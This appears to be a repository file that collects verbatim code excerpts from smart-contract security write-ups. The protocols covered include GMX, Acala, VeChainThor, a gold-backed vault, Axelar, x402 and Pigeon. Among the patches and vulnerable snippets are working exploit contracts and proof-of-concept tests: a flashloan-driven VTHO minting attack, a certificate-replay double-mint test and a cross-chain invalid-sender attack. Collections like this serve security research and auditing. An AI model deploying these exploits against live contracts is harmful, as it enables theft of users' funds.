# Payloads — smart-contract

_Verbatim payload / request patterns extracted from findings in this repo. Nothing invented._

## 1. Rounding-down precision loss → repeated 1-wei mint leaching free tokens
- Researcher: @DevDacian
- Post: https://x.com/DevDacian/status/1724351803846975607
- Sources: `posts/DevDacian/ARCHIVE.md`, `data/x_posts.jsonl`

```
Repeatedly mint 1 wei when share calculation rounds down to zero
```

## 1. EtherFi helper contract hack — three holes lined up
- Researcher: @kankodu
- Post: https://x.com/kankodu/status/2098377603396915590
- Sources: `posts/kankodu/2026-09-11-2098377603396915590.md`

```
Chain: unchecked callback return in AtomicQueue + victim stale approval + EIP-7702 delegation so the EOA executes attacker code on callback
```

## 2. 🛡 Critical bug in Solidity 0.8.28–0.8.33 involving clearing of transient and persistent storage
- Source: `telegram writeups (verbatim excerpts)`

```
contract OverwriteStorage {
    // ---- persistent storage ----
    address public owner;
    mapping(uint256 => address) public delegates;
    // ---- transient storage ----
    address transient _lock;
    constructor() { owner = msg.sender; }
    function clearDelegate(uint256 id) external {
        delete delegates[id];
    }
    function guarded() external {
        require(_lock == address(0), "locked");
        _lock = msg.sender;
        // ... protected logic ...
        delete _lock;
    }
}
```

## 3. 🛡 Critical bug in Solidity 0.8.28–0.8.33 involving clearing of transient and persistent storage
- Source: `telegram writeups (verbatim excerpts)`

```
contract OverwriteTransient {
    // ---- persistent storage ----
    mapping(uint256 => address) public approvals;
    // ---- transient storage ----
    address transient _caller;
    function approve(address spender, uint256 id) external {
        approvals[id] = spender;
    }
    function run(bytes calldata) external {
        require(_caller == address(0), "reentrant");
        _caller = msg.sender;
        // ... callback logic ...
        delete _caller;
    }
    function revokeApproval(uint256 id) external {
        delete approvals[id];
    }
}
```

## 4. 🛡 Critical bug in Solidity 0.8.28–0.8.33 involving clearing of transient and persistent storage
- Source: `telegram writeups (verbatim excerpts)`

```
function storage_set_to_zero_t_uint256(slot, offset) {
    let zero_0 := zero_value_for_split_t_uint256()
    update_storage_value_t_uint256_to_t_uint256(slot, offset, zero_0)
}
```

## 5. 🛡 Critical bug in Solidity 0.8.28–0.8.33 involving clearing of transient and persistent storage
- Source: `telegram writeups (verbatim excerpts)`

```
function transient_storage_set_to_zero_t_uint256(slot, offset) {
    let zero_0 := zero_value_for_split_t_uint256()
    update_transient_storage_value_t_uint256_to_t_uint256(slot, offset, zero_0)
}
```

## 6. 🛡 Critical bug in Solidity 0.8.28–0.8.33 involving clearing of transient and persistent storage
- Source: `telegram writeups (verbatim excerpts)`

```
// libsolidity/codegen/MultiUseYulFunctionCollector.cpp
std::string MultiUseYulFunctionCollector::createFunction(std::string const& _name, std::function<std::string()> const& _creator)
{
    if (!m_requestedFunctions.count(_name))     // first call only
    {
        m_requestedFunctions.insert(_name);
        std::string fun = _creator();           // generator runs once
        // ... (assertions omitted)
        m_code += std::move(fun);
    }
    return _name;                               // all calls return same name
}
```

## 7. 🛡️ GMX V1 Hack of $42 Million Due to Smart Contract Vulnerability
- Source: `telegram writeups (verbatim excerpts)`

```
function getAum(bool maximise) public view returns (uint256) {
    ...
    uint256 price = maximise ? vault.getMaxPrice(token) : vault.getMinPrice(token);
    ...
    uint256 size = _vault.globalShortSizes(token);
    if (size > 0) {
        (uint256 delta, bool hasProfit) = getGlobalShortDelta(token, price, size);
        if (!hasProfit) {
            aum = aum.add(delta); // Unrealized short losses are added to AUM
        } else {
            shortProfits = shortProfits.add(delta);
        }
    }
    ...
}
```

## 8. 🛑 Critical vulnerability in Acala could have stopped block production
- Source: `telegram writeups (verbatim excerpts)`

```
pub fn bump_current_era(amount: EraIndex) -> DispatchResult {
    let previous_era = Self::relay_chain_current_era();
    let new_era = previous_era.saturating_add(amount);
    /* snippet of code */
    let res = || -> DispatchResult {
        TotalVoidLiquid::<T>::put(0);
        Self::process_staking_rewards(new_era, previous_era)?;
        Self::process_scheduled_unbond(new_era)?;
        Self::process_to_bond_pool()?;
        Self::process_redeem_requests(new_era)?;
        Self::process_nominate(new_era)?;
        Ok(())
    }();
    /* snippet of code */
}
```

## 9. 🛑 Critical vulnerability in Acala could have stopped block production
- Source: `telegram writeups (verbatim excerpts)`

```
pub fn process_redeem_requests(new_era: EraIndex) -> DispatchResult {
    let era_index_to_expire = new_era + T::BondingDuration::get();
    let total_bonded = TotalStakingBonded::<T>::get();
    let mut total_redeem_amount: Balance = Zero::zero();
    let mut remain_total_bonded = total_bonded;
    // iter RedeemRequests and insert to Unbondings if remain_total_bonded is enough.
    for (redeemer, (redeem_amount, _)) in RedeemRequests::<T>::iter() {
        let redemption_amount = Self::convert_liquid_to_staking(redeem_amount)?;
        if remain_total_bonded >= redemption_amount {
            /* snippet of code */
        } else {
            break;
        }
    }
```

## 10. 🛡️ VeChainThor VTHO Minting Flaw Patched
- Source: `telegram writeups (verbatim excerpts)`

```
OnSuicideContract: func(_ *vm.EVM, contractAddr, tokenReceiver common.Address) {
			amount, err := rt.state.GetEnergy(thor.Address(contractAddr), rt.ctx.Time)
			if err != nil {
				panic(err)
			}
			if amount.Sign() != 0 {
				// add remained energy of suiciding contract to receiver.
				// no need to clear contract's energy, vm will delete the whole contract later.
				receiverEnergy, err := rt.state.GetEnergy(thor.Address(tokenReceiver), rt.ctx.Time)
				if err != nil {
					panic(err)
				}
				if err := rt.state.SetEnergy(
					thor.Address(tokenReceiver),
					new(big.Int).Add(receiverEnergy, amount),
					rt.ctx.Time); err != nil {
					panic(err)
				}
				// see ERC20's Transfer event
				topics := []common.Hash{
					common.Hash(energyTransferEvent.ID()),
					common.BytesToHash(contractAddr[:]),
					common.BytesToHash(tokenReceiver[:]),
				}
				data, err := energyTransferEvent.Encode(amount)
				if err != nil {
					panic(err)
				}
				stateDB.AddLog(&types.Log{
					Address: common.Address(builtin.Energy.Address),
					Topics:  topics,
					Data:    data,
				})
			}
			if amount := stateDB.GetBalance(contractAddr); amount.Sign() != 0 {
				stateDB.AddBalance(tokenReceiver, amount)
				stateDB.AddTransfer(&tx.Transfer{
					Sender:    thor.Address(contractAddr),
					Recipient: thor.Address(tokenReceiver),
					Amount:    amount,
				})
			}
		},
      .......
}
```

## 11. 🛡️ VeChainThor VTHO Minting Flaw Patched
- Source: `telegram writeups (verbatim excerpts)`

```
pragma solidity 0.8.10;
import "./Flashloan.sol";
interface IEnergy {
    function balanceOf(address _owner) external view returns (uint256 balance);
}
contract Suicidal {
    function commitSuicide() external {
        selfdestruct(payable(msg.sender)); // self destruct to basin
    }
    fallback() external payable {}
    receive() external payable {}
}
contract Basin {
    Suicidal public immutable suicidal;
    constructor() payable {
        suicidal = new Suicidal();
    }
    function trigger() external {
        Suicidal(suicidal).commitSuicide();
        payable(msg.sender).call{value: address(this).balance}("");
    }
}
contract Attack {
    Basin[] public basins;
    Flashloan public flashLoan;
    
    constructor(address _flashLoan) {
        flashLoan = Flashloan(payable(_flashLoan));
    }
    
    function deployBasinAccounts(uint n) external payable {
        require(msg.value >= n, "not enough funds");
        for (uint i; i < n;) {
            basins.push(new Basin{value: 1}());
            unchecked { i++; }
        }
    }
    function run(uint amount) external {
        flashLoan.flashLoan(amount);
    }
    function receiveFlashloan(uint amount) external payable {
        uint basinsLength = basins.length;
        for (uint i = 0; i < basinsLength;) {
            payable(address(basins[i].suicidal())).transfer(amount);
            basins[i].trigger();
            unchecked { i++; }
        }
        payable(msg.sender).transfer(amount);
    }
    function getEnergyInBasins() external view returns (uint[] memory) {
        uint basinsLength = basins.length;
        uint[] memory results = new uint[](basinsLength);
        for (uint i = 0; i < basinsLength;) {
            results[i] = IEnergy(0x0000000000000000000000000000456E65726779).balanceOf(address(basins[i]));
            unchecked { i++; }
        }
        return results;
    }
    fallback() external payable {}
    receive() external payable {}
}
```

## 12. 🛡️ VeChainThor VTHO Minting Flaw Patched
- Source: `telegram writeups (verbatim excerpts)`

```
pragma solidity 0.8.10;
interface IFlashloanReceiver {
    function receiveFlashloan(uint amount) external payable;
}
contract Flashloan {
    constructor() payable {}
    receive() external payable {}
    fallback() external payable {}
    function flashLoan(uint amount) external {
        uint balanceBefore = address(this).balance;
        IFlashloanReceiver(msg.sender).receiveFlashloan{value: amount}(amount);
        require(address(this).balance >= balanceBefore);
    }
}
```

## 13. 🛡️ Proper use of require in DeFi for protocol security
- Source: `telegram writeups (verbatim excerpts)`

```
function operate(
     Storage.State storage state,
     Account.Info[] memory accounts,
     Actions.ActionArgs[] memory actions
 )
     public
 {
     Events.logOperation();
     _verifyInputs(accounts, actions);
     (
         bool[] memory primaryAccounts,
         Cache.MarketCache memory cache
     ) = _runPreprocessing(
         state,
         accounts,
         actions
     );
     _runActions(
         state,
         accounts,
         actions,
         cache
     );
     _verifyFinalState(
         state,
         accounts,
         primaryAccounts,
         cache
     );
 }
```

## 14. 🕵🏽 QuillAudits Finds Certificate Replay Bug in Gold-Backed Vault
- Source: `telegram writeups (verbatim excerpts)`

```
1certificatePositions[id] =
2    VaultTypes.CertificatePosition({state: VaultTypes.CertificateState.OutsideVault, activeRequestId: 0});
3nft.transferFrom(me, recipient, id);
4
```

## 15. 🕵🏽 QuillAudits Finds Certificate Replay Bug in Gold-Backed Vault
- Source: `telegram writeups (verbatim excerpts)`

```
1mkdir gold-poc && cd gold-poc
2forge init --no-git .
3forge install OpenZeppelin/openzeppelin-contracts --no-git
4
```

## 16. 🕵🏽 QuillAudits Finds Certificate Replay Bug in Gold-Backed Vault
- Source: `telegram writeups (verbatim excerpts)`

```
1// SPDX-License-Identifier: MIT
2pragma solidity ^0.8.24;
3
4/// @notice Minimal illustrative reproduction of the position-tracking types
5/// referenced in the finding. Not the audited source.
6library VaultTypes {
7    enum CertificateState {
8        None,
9        Vaulted,
10        OutsideVault
11    }
12
13    struct CertificatePosition {
14        CertificateState state;
15        uint256 activeRequestId;
16    }
17}
18
```

## 17. 🕵🏽 QuillAudits Finds Certificate Replay Bug in Gold-Backed Vault
- Source: `telegram writeups (verbatim excerpts)`

```
1// SPDX-License-Identifier: MIT
2pragma solidity ^0.8.24;
3
4import {ERC721} from "@openzeppelin/contracts/token/ERC721/ERC721.sol";
5
6/// @notice Minimal illustrative reproduction. Represents a custody certificate
7/// for one physical gold bar held in the vault. Not the audited source.
8contract CertificatesNFT is ERC721 {
9    address public immutable vault;
10
11    modifier onlyVault() {
12        require(msg.sender == vault, "CertificatesNFT: not vault");
13        _;
14    }
15
16    constructor(address _vault) ERC721("Gold Custody Certificate", "CERT") {
17        vault = _vault;
18    }
19
20    function mint(address to, uint256 id) external onlyVault {
21        _mint(to, id);
22    }
23
24    /// @dev Only the vault can burn, and only while the vault itself holds
25    /// the certificate. This is exactly the situation at the moment physical
26    /// gold is released, which is the call site this finding is about.
27    function burn(uint256 id) external onlyVault {
28        require(ownerOf(id) == vault, "CertificatesNFT: vault must hold certificate");
29        _burn(id);
30    }
31}
32
```

## 18. 🕵🏽 QuillAudits Finds Certificate Replay Bug in Gold-Backed Vault
- Source: `telegram writeups (verbatim excerpts)`

```
1// SPDX-License-Identifier: MIT
2pragma solidity ^0.8.24;
3
4import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
5
6/// @notice Minimal illustrative reproduction of the tokenized-gold claim
7/// token. Not the audited source, and not the real token name.
8contract ClaimToken is ERC20 {
9    address public immutable vault;
10
11    modifier onlyVault() {
12        require(msg.sender == vault, "ClaimToken: not vault");
13        _;
14    }
15
16    constructor(address _vault) ERC20("Vault Gold Claim", "CLAIM") {
17        vault = _vault;
18    }
19
20    function mint(address to, uint256 amount) external onlyVault {
21        _mint(to, amount);
22    }
23
24    function burnFrom(address from, uint256 amount) external onlyVault {
25        _burn(from, amount);
26    }
27}
28
```

## 19. 🕵🏽 QuillAudits Finds Certificate Replay Bug in Gold-Backed Vault
- Source: `telegram writeups (verbatim excerpts)`

```
1// SPDX-License-Identifier: MIT
2pragma solidity ^0.8.24;
3
4import {CertificatesNFT} from "./CertificatesNFT.sol";
5import {ClaimToken} from "./ClaimToken.sol";
6import {VaultTypes} from "./VaultTypes.sol";
7
8/// @notice Minimal illustrative reproduction of the vault's certificate
9/// lifecycle, including the vulnerable release path described in the
10/// finding. Not the audited source, trimmed to the mechanics that matter.
11contract GoldVaultVulnerable {
12    CertificatesNFT public immutable certNFT;
13    ClaimToken public immutable claimToken;
14    address public immutable certifier;
15
16    uint256 public constant CLAIM_PER_BAR = 1_000e18;
17
18    mapping(uint256 => VaultTypes.CertificatePosition) public certificatePositions;
19    mapping(bytes32 => bool) public usedCustodyRefs;
20    mapping(uint256 => bool) public serialRegistered;
21
22    modifier onlyCertifier() {
23        require(msg.sender == certifier, "GoldVault: not certifier");
24        _;
25    }
26
27    constructor(address _certifier) {
28        certifier = _certifier;
29        certNFT = new CertificatesNFT(address(this));
30        claimToken = new ClaimToken(address(this));
31    }
32
33    /// @notice Bar arrival. Strongly validated: certifier-gated, and the
34    /// custody reference proving the bar arrived can only be used once.
35    function registerNewBar(address to, uint256 certId, uint256 serial, bytes32 custodyRef)
36        external
37        onlyCertifier
38    {
39        require(!serialRegistered[serial], "GoldVault: serial already registered");
40        require(!usedCustodyRefs[custodyRef], "GoldVault: custody ref already used");
41        usedCustodyRefs[custodyRef] = true;
42        serialRegistered[serial] = true;
43
44        certNFT.mint(address(this), certId); // certificate stays with the vault while the bar is inside
45        certificatePositions[certId] =
46            VaultTypes.CertificatePosition({state: VaultTypes.CertificateState.Vaulted, activeRequestId: 0});
47        claimToken.mint(to, CLAIM_PER_BAR);
48    }
49
50    /// @notice Re-presenting an existing certificate. No certifier check and
51    /// no custody reference, open to anyone holding a certificate that is
52    /// currently marked OutsideVault.
53    function depositCertificate(uint256 certId) external {
54        require(
55            certificatePositions[certId].state == VaultTypes.CertificateState.OutsideVault,
56            "GoldVault: certificate not outside vault"
57        );
58        certNFT.transferFrom(msg.sender, address(this), certId);
59        certificatePositions[certId] =
60            VaultTypes.CertificatePosition({state: VaultTypes.CertificateState.Vaulted, activeRequestId: 0});
61        claimToken.mint(msg.sender, CLAIM_PER_BAR);
62    }
63
64    /// @notice Physical release. This is the call site the finding is about.
65    function release(uint256 certId, address recipient) external {
66        require(
67            certificatePositions[certId].state == VaultTypes.CertificateState.Vaulted,
68            "GoldVault: certificate not vaulted"
69        );
70        claimToken.burnFrom(msg.sender, CLAIM_PER_BAR);
71
72        // --- vulnerable: hands a fully valid certificate back instead of retiring it ---
73        certificatePositions[certId] =
74            VaultTypes.CertificatePosition({state: VaultTypes.CertificateState.OutsideVault, activeRequestId: 0});
75        certNFT.transferFrom(address(this), recipient, certId);
76    }
77}
78
```

## 20. 🕵🏽 QuillAudits Finds Certificate Replay Bug in Gold-Backed Vault
- Source: `telegram writeups (verbatim excerpts)`

```
1// SPDX-License-Identifier: MIT
2pragma solidity ^0.8.24;
3
4import {Test, console2} from "forge-std/Test.sol";
5import {GoldVaultVulnerable} from "../src/GoldVaultVulnerable.sol";
6import {VaultTypes} from "../src/VaultTypes.sol";
7import {CertificatesNFT} from "../src/CertificatesNFT.sol";
8
9contract GoldSoldTwiceTest is Test {
10    address certifier = makeAddr("certifier");
11    address customer = makeAddr("customer");
12
13    uint256 constant CERT_ID = 1;
14    uint256 constant SERIAL = 42;
15    bytes32 constant CUSTODY_REF = keccak256("bar-42-arrival");
16
17    function test_ReleasedCertificateCanBeRedepositedForFreshClaim() public {
18        GoldVaultVulnerable vault = new GoldVaultVulnerable(certifier);
19
20        // One physical bar arrives and is registered. This is the strongly
21        // validated path: certifier-gated, one-time custody reference.
22        vm.prank(certifier);
23        vault.registerNewBar(customer, CERT_ID, SERIAL, CUSTODY_REF);
24        console2.log(
25            "bar registered, one time only  | claim balance:",
26            vault.claimToken().balanceOf(customer) / 1e18
27        );
28
29        assertEq(
30            vault.claimToken().balanceOf(customer),
31            vault.CLAIM_PER_BAR(),
32            "customer should hold 1 bar of claim tokens"
33        );
34
35        // Customer redeems: burns claim tokens, takes the physical gold out.
36        vm.startPrank(customer);
37        vault.release(CERT_ID, customer);
38        vm.stopPrank();
39        console2.log(
40            "gold released to customer      | claim balance:",
41            vault.claimToken().balanceOf(customer) / 1e18
42        );
43
44        assertEq(
45            vault.claimToken().balanceOf(customer),
46            0,
47            "claim tokens were burned on release"
48        );
49        assertEq(
50            vault.certNFT().ownerOf(CERT_ID),
51            customer,
52            "certificate came back to the customer intact"
53        );
54        (VaultTypes.CertificateState state, ) = vault.certificatePositions(
55            CERT_ID
56        );
57        assertEq(
58            uint8(state),
59            uint8(VaultTypes.CertificateState.OutsideVault),
60            "certificate still marked valid"
61        );
62
63        // The gold has left the building. The certificate for it has not
64        // been touched. Hand it straight back in.
65        vm.startPrank(customer);
66        vault.certNFT().approve(address(vault), CERT_ID);
67        vault.depositCertificate(CERT_ID);
68        vm.stopPrank();
69        console2.log(
70            "same certificate redeposited    | claim balance:",
71            vault.claimToken().balanceOf(customer) / 1e18
72        );
73
74        // Fresh claim tokens, minted against a bar that is no longer in the vault.
75        assertEq(
76            vault.claimToken().balanceOf(customer),
77            vault.CLAIM_PER_BAR(),
78            "customer minted a second bar of claim tokens against the same, already-withdrawn gold"
79        );
80    }
81}
82
```

## 21. 🕵🏽 QuillAudits Finds Certificate Replay Bug in Gold-Backed Vault
- Source: `telegram writeups (verbatim excerpts)`

```
1forge test --match-contract GoldSoldTwiceTest -vv
2
```

## 22. 🕵🏽 QuillAudits Finds Certificate Replay Bug in Gold-Backed Vault
- Source: `telegram writeups (verbatim excerpts)`

```
1  certificatePositions[id] =
2-     VaultTypes.CertificatePosition({state: VaultTypes.CertificateState.OutsideVault, activeRequestId: 0});
3-     nft.transferFrom(me, recipient, id);
4+     VaultTypes.CertificatePosition({state: VaultTypes.CertificateState.None, activeRequestId: 0});
5+     nft.burn(id);
6
```

## 23. 🕵🏽 QuillAudits Finds Certificate Replay Bug in Gold-Backed Vault
- Source: `telegram writeups (verbatim excerpts)`

```
1// src/GoldVaultFixed.sol, patched release()
2function release(uint256 certId, address recipient) external {
3    require(
4        certificatePositions[certId].state == VaultTypes.CertificateState.Vaulted,
5        "GoldVault: certificate not vaulted"
6    );
7    claimToken.burnFrom(msg.sender, CLAIM_PER_BAR);
8
9    certificatePositions[certId] =
10        VaultTypes.CertificatePosition({state: VaultTypes.CertificateState.None, activeRequestId: 0});
11    certNFT.burn(certId);
12}
13
```

## 24. 🚨 Axelar Bug Could Halt Cross-Chain Operations
- Source: `telegram writeups (verbatim excerpts)`

```
event ContractCall(
        address indexed sender,
        string destinationChain,
        string destinationContractAddress,
        bytes32 indexed payloadHash,
        bytes payload
    );
// Source: https://github.com/axelarnetwork/axelar-cgp-solidity/blob/83012e6f6fb721d7ffaaec9426fdac3c02fced2e/contracts/interfaces/IAxelarGateway.sol#L29
```

## 25. 🚨 Axelar Bug Could Halt Cross-Chain Operations
- Source: `telegram writeups (verbatim excerpts)`

```
# Maximum size of request body, in bytes
max_body_bytes = 1000000
# Source: https://github.com/axelarnetwork/axelarate-community/blob/95ac438ea31e954acf0bdd556b43e3933be994ab/configuration/config.toml#L146
```

## 26. 💼 RWA Tokenization Hits Scale
- Source: `telegram writeups (verbatim excerpts)`

```
1// Oracle price sanity check — prevent catastrophic mispricing
2function getValidatedPrice(
3    AggregatorV3Interface feed,
4    uint256 maxStaleness,
5    uint256 minPrice,
6    uint256 maxPrice
7) internal view returns (uint256) {
8    (
9        uint80 roundId,
10        int256 answer,
11        ,
12        uint256 updatedAt,
13        uint80 answeredInRound
14    ) = feed.latestRoundData();
15
16    // Check for stale data
17    require(
18        block.timestamp - updatedAt <= maxStaleness,
19        "Oracle: stale price"
20    );
21
22    // Check round completeness
23    require(answeredInRound >= roundId, "Oracle: incomplete round");
24
25    // Check price is positive
26    require(answer > 0, "Oracle: non-positive price");
27
28    uint256 price = uint256(answer);
29
30    // Circuit breaker: reject prices outside expected bounds
31    require(
32        price >= minPrice && price <= maxPrice,
33        "Oracle: price outside circuit breaker bounds"
34    );
35
36    return price;
37}
```

## 27. 💼 RWA Tokenization Hits Scale
- Source: `telegram writeups (verbatim excerpts)`

```
1bytes32 public constant MINTER_ROLE = keccak256("MINTER_ROLE");
2bytes32 public constant PAUSER_ROLE = keccak256("PAUSER_ROLE");
3bytes32 public constant UPGRADER_ROLE = keccak256("UPGRADER_ROLE");
4bytes32 public constant COMPLIANCE_ROLE = keccak256("COMPLIANCE_ROLE");
5
6function mint(address to, uint256 amount)
7    external
8    onlyRole(MINTER_ROLE)
9{
10    require(amount <= mintCap, "Exceeds mint cap");
11    _mint(to, amount);
12    emit Minted(to, amount, msg.sender);
13}
```

## 28. x402 integration security
- Source: `telegram writeups (verbatim excerpts)`

```
const https = require('https');
const expectedFingerprint = 'SHA256:...';
const agent = new https.Agent({
  checkServerIdentity: (host, cert) => {
    const fingerprint = cert.fingerprint256;
    if (fingerprint !== expectedFingerprint) {
      throw new Error('Certificate fingerprint mismatch');
    }
  }
});
```

## 29. x402 integration security
- Source: `telegram writeups (verbatim excerpts)`

```
// Use cryptographically secure random number generation
const crypto = require('crypto');
function generateSecureNonce() {
  const timestamp = Date.now();
  const random = crypto.randomBytes(24); // 192 bits of entropy
  const nonce = Buffer.concat([
    Buffer.from(timestamp.toString(16).padStart(16, '0'), 'hex'),
    random
  ]);
  return '0x' + nonce.toString('hex');
}
```

## 30. x402 integration security
- Source: `telegram writeups (verbatim excerpts)`

```
const HDWalletProvider = require('@truffle/hdwallet-provider');
const mnemonic = process.env.AGENT_WALLET_MNEMONIC; // Stored in HSM
const provider = new HDWalletProvider({
  mnemonic: mnemonic,
  providerOrUrl: rpcEndpoint,
  addressIndex: 0, // Derive agent-specific keys
  numberOfAddresses: 10
});
```

## 31. x402 integration security
- Source: `telegram writeups (verbatim excerpts)`

```
contract AgentWallet {
  mapping(address => uint256) public dailySpendLimit;
  mapping(address => uint256) public dailySpent;
  mapping(address => uint256) public lastResetTime;
  
  function authorizePayment(address agent, uint256 amount) external {
    if (block.timestamp - lastResetTime[agent] >= 1 days) {
      dailySpent[agent] = 0;
      lastResetTime[agent] = block.timestamp;
    }
    
    require(
      dailySpent[agent] + amount <= dailySpendLimit[agent],
      "Daily limit exceeded"
    );
    
    dailySpent[agent] += amount;
    // Execute payment...
  }
}
```

## 32. x402 integration security
- Source: `telegram writeups (verbatim excerpts)`

```
const APPROVED_TOKENS = {
  'base-mainnet': {
    'USDC': '0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913',
    // Only include audited, verified tokens
  }
};
function validateToken(network, tokenAddress) {
  const approvedTokens = APPROVED_TOKENS[network];
  return Object.values(approvedTokens).includes(tokenAddress);
}
```

## 33. x402 integration security
- Source: `telegram writeups (verbatim excerpts)`

```
const { ethers } = require('ethers');
async function verifyX402Payment(paymentHeader, expectedAmount, recipientAddress) {
  try {
    const payment = JSON.parse(paymentHeader);
    
    // 1. Validate payment scheme
    if (payment.scheme !== 'exact') {
      throw new Error('Unsupported payment scheme');
    }
    
    // 2. Extract authorization
    const auth = payment.payload.authorization;
    
    // 3. Verify recipient
    if (auth.to.toLowerCase() !== recipientAddress.toLowerCase()) {
      throw new Error('Payment to incorrect recipient');
    }
    
    // 4. Verify amount
    if (BigInt(auth.value) < BigInt(expectedAmount)) {
      throw new Error('Insufficient payment amount');
    }
    
    // 5. Check time validity
    const now = Math.floor(Date.now() / 1000);
    if (auth.validAfter > now || auth.validBefore < now) {
      throw new Error('Payment authorization expired');
    }
    
    // 6. Verify EIP-712 signature
    const domain = {
      name: 'USD Coin',
      version: '2',
      chainId: payment.network === 'base-mainnet' ? 8453 : 84532,
      verifyingContract: getTokenAddress(payment.network)
    };
    
    const types = {
      TransferWithAuthorization: [
        { name: 'from', type: 'address' },
        { name: 'to', type: 'address' },
        { name: 'value', type: 'uint256' },
        { name: 'validAfter', type: 'uint256' },
        { name: 'validBefore', type: 'uint256' },
        { name: 'nonce', type: 'bytes32' }
      ]
    };
    
    const recoveredAddress = ethers.verifyTypedData(
      domain,
      types,
      auth,
      payment.payload.signature
    );
    
    if (recoveredAddress.toLowerCase() !== auth.from.toLowerCase()) {
      throw new Error('Invalid signature');
    }
    
    // 7. Submit to facilitator for on-chain settlement
    await submitToFacilitator(payment);
    
    return { valid: true, payer: auth.from };
    
  } catch (error) {
    console.error('Payment verification failed:', error);
    return { valid: false, error: error.message };
  }
}
```

## 34. x402 integration security
- Source: `telegram writeups (verbatim excerpts)`

```
const rateLimit = require('express-rate-limit');
const RedisStore = require('rate-limit-redis');
// Layer 1: Global rate limit
const globalLimiter = rateLimit({
  store: new RedisStore({
    client: redisClient,
    prefix: 'x402:global:'
  }),
  windowMs: 60 * 1000, // 1 minute
  max: 100, // 100 requests per minute per IP
  message: 'Too many payment requests'
});
// Layer 2: Per-resource rate limit
const resourceLimiter = rateLimit({
  store: new RedisStore({
    client: redisClient,
    prefix: 'x402:resource:'
  }),
  windowMs: 60 * 1000,
  max: 10, // 10 requests per resource per minute
  keyGenerator: (req) => `${req.ip}:${req.path}`
});
```

## 35. x402 integration security
- Source: `telegram writeups (verbatim excerpts)`

```
const provider = new ethers.JsonRpcProvider(rpcUrl);
async function monitorPaymentSettlement(nonce) {
  const filter = {
    address: tokenContract,
    topics: [
      ethers.id('AuthorizationUsed(address,bytes32)'),
      null,
      ethers.hexlify(nonce)
    ]
  };
  
  const logs = await provider.getLogs(filter);
  
  if (logs.length === 0) {
    alertSecurityTeam('Payment settlement failed', { nonce });
  }
}
```

## 36. x402 integration security
- Source: `telegram writeups (verbatim excerpts)`

```
import { BrowserProvider, formatUnits } from 'ethers';
async function requestX402Payment(paymentRequirements) {
  // 1. Verify HTTPS connection
  if (window.location.protocol !== 'https:') {
    throw new Error('x402 payments require HTTPS');
  }
  
  // 2. Display clear authorization request to user
  const usdcAmount = formatUnits(paymentRequirements.value, 6);
  const confirmed = await showPaymentModal({
    recipient: paymentRequirements.to,
    amount: `${usdcAmount} USDC`,
    service: paymentRequirements.resource,
    network: paymentRequirements.network
  });
  
  if (!confirmed) {
    throw new Error('User rejected payment');
  }
  
  // 3. Request wallet signature
  const provider = new BrowserProvider(window.ethereum);
  const signer = await provider.getSigner();
  
  const signature = await signer.signTypedData(
    domain,
    types,
    paymentRequirements
  );
  
  return signature;
}
```

## 37. x402 integration security
- Source: `telegram writeups (verbatim excerpts)`

```
// Maintain allowlist of trusted x402 providers
const TRUSTED_PROVIDERS = {
  'api.example.com': {
    recipientAddress: '0x...',
    maxExpectedAmount: '1.00',
    networks: ['base-mainnet']
  }
};
function validatePaymentRequest(request, origin) {
  const provider = TRUSTED_PROVIDERS[origin];
  if (!provider) {
    throw new Error('Unknown payment provider');
  }
  
  if (request.to !== provider.recipientAddress) {
    throw new Error('Recipient address mismatch');
  }
  
  if (parseFloat(request.value) > parseFloat(provider.maxExpectedAmount)) {
    throw new Error('Amount exceeds expected maximum');
  }
}
```

## 38. 🕊️ Pigeon — Protection for Cross-Chain Applications
- Source: `telegram writeups (verbatim excerpts)`

```
contract VulnerableContract {
    uint256 public value;
    IMailbox public constant mailbox = IMailbox(0x35231d4c2D8B8ADcB5617A638A0c4548684c7C70);
    /// @dev this contract is vulnerable here, it don't validate the sender
    function handle(uint32, bytes32, bytes calldata _message) external {
        require(msg.sender == address(mailbox));
        value = abi.decode(_message, (uint256));
    }
}
```

## 39. 🕊️ Pigeon — Protection for Cross-Chain Applications
- Source: `telegram writeups (verbatim excerpts)`

```
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;
import "forge-std/Test.sol";
import "pigeon/hyperlane/HyperlaneHelper.sol";
```

## 40. 🕊️ Pigeon — Protection for Cross-Chain Applications
- Source: `telegram writeups (verbatim excerpts)`

```
contract CrossChainBugPoc is Test {
    HyperlaneHelper public hyperlaneHelper;
    VulnerableContract public vulnerableContract;
    address usualCaller = address(42);
    address maliciousCaller = address(420);
    uint256 public L1_FORK_ID;
    uint256 public L2_FORK_ID;
    uint32 constant L1_DOMAIN = 1;
    uint32 constant L2_DOMAIN = 137;
    address public constant L1_HLMailbox = 0x35231d4c2D8B8ADcB5617A638A0c4548684c7C70;
    address public constant L2_HLMailbox = 0x35231d4c2D8B8ADcB5617A638A0c4548684c7C70;
    function setUp() public {
        L2_FORK_ID = vm.createFork("https://polygon-rpc.com");
        vulnerableContract = new VulnerableContract();
        L1_FORK_ID = vm.createSelectFork("https://eth.llamarpc.com");
        hyperlaneHelper = new HyperlaneHelper();
    }
    // ... PoC test functions ...
}
```

## 41. 🕊️ Pigeon — Protection for Cross-Chain Applications
- Source: `telegram writeups (verbatim excerpts)`

```
function testInvalidSenderAttack() public {
        // Record logs on the source chain
        vm.recordLogs();
        vm.prank(usualCaller);
        IMailbox(L1_HLMailbox).dispatch(
            L2_DOMAIN, bytes32(uint256(uint160(address(vulnerableContract)))), abi.encode(uint256(100_000_000))
        );
        // Simulate the first cross-chain message transfer
        hyperlaneHelper.help(L1_HLMailbox, L2_HLMailbox, L2_FORK_ID, vm.getRecordedLogs());
        // Check the state on the destination chain
        vm.selectFork(L2_FORK_ID);
        assertEq(VulnerableContract(vulnerableContract).value(), 100_000_000);
        vm.selectFork(L1_FORK_ID);
        // Now a hacker tries to set the value to zero again
        vm.recordLogs();
        vm.prank(maliciousCaller);
        IMailbox(L1_HLMailbox).dispatch(
            L2_DOMAIN, bytes32(uint256(uint160(address(vulnerableContract)))), abi.encode(uint256(0))
        );
        // Simulate the first cross-chain message transfer
        hyperlaneHelper.help(L1_HLMailbox, L2_HLMailbox, L2_FORK_ID, vm.getRecordedLogs());
        // Check the state on the destination chain
        vm.selectFork(L2_FORK_ID);
        assertEq(VulnerableContract(vulnerableContract).value(), 0);
    }
```

## 42. 🛡️ EIP-7702: Whitelist Bypass Vulnerability
- Source: `telegram writeups (verbatim excerpts)`

```
import { walletClient } from "./client.js";
